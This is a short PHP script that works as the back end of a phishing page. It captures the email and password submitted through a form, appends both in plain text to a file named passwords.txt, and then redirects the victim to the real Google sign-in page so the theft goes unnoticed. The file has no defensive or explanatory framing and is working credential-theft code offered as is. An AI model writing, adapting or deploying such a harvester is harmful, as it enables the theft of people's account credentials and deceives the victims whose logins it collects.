<?php
// Get the username and password from the form
$email = $_POST['email'];
$password = $_POST['password'];

// Create the text to save
$text = "Email: " . $email . "\nPassword: " . $password . "\n\n";

// Save the credentials to a file named "passwords.txt"
file_put_contents('passwords.txt', $text, FILE_APPEND);

// Redirect the user to the real Google login page
header('Location: https://accounts.google.com');
exit();
?>
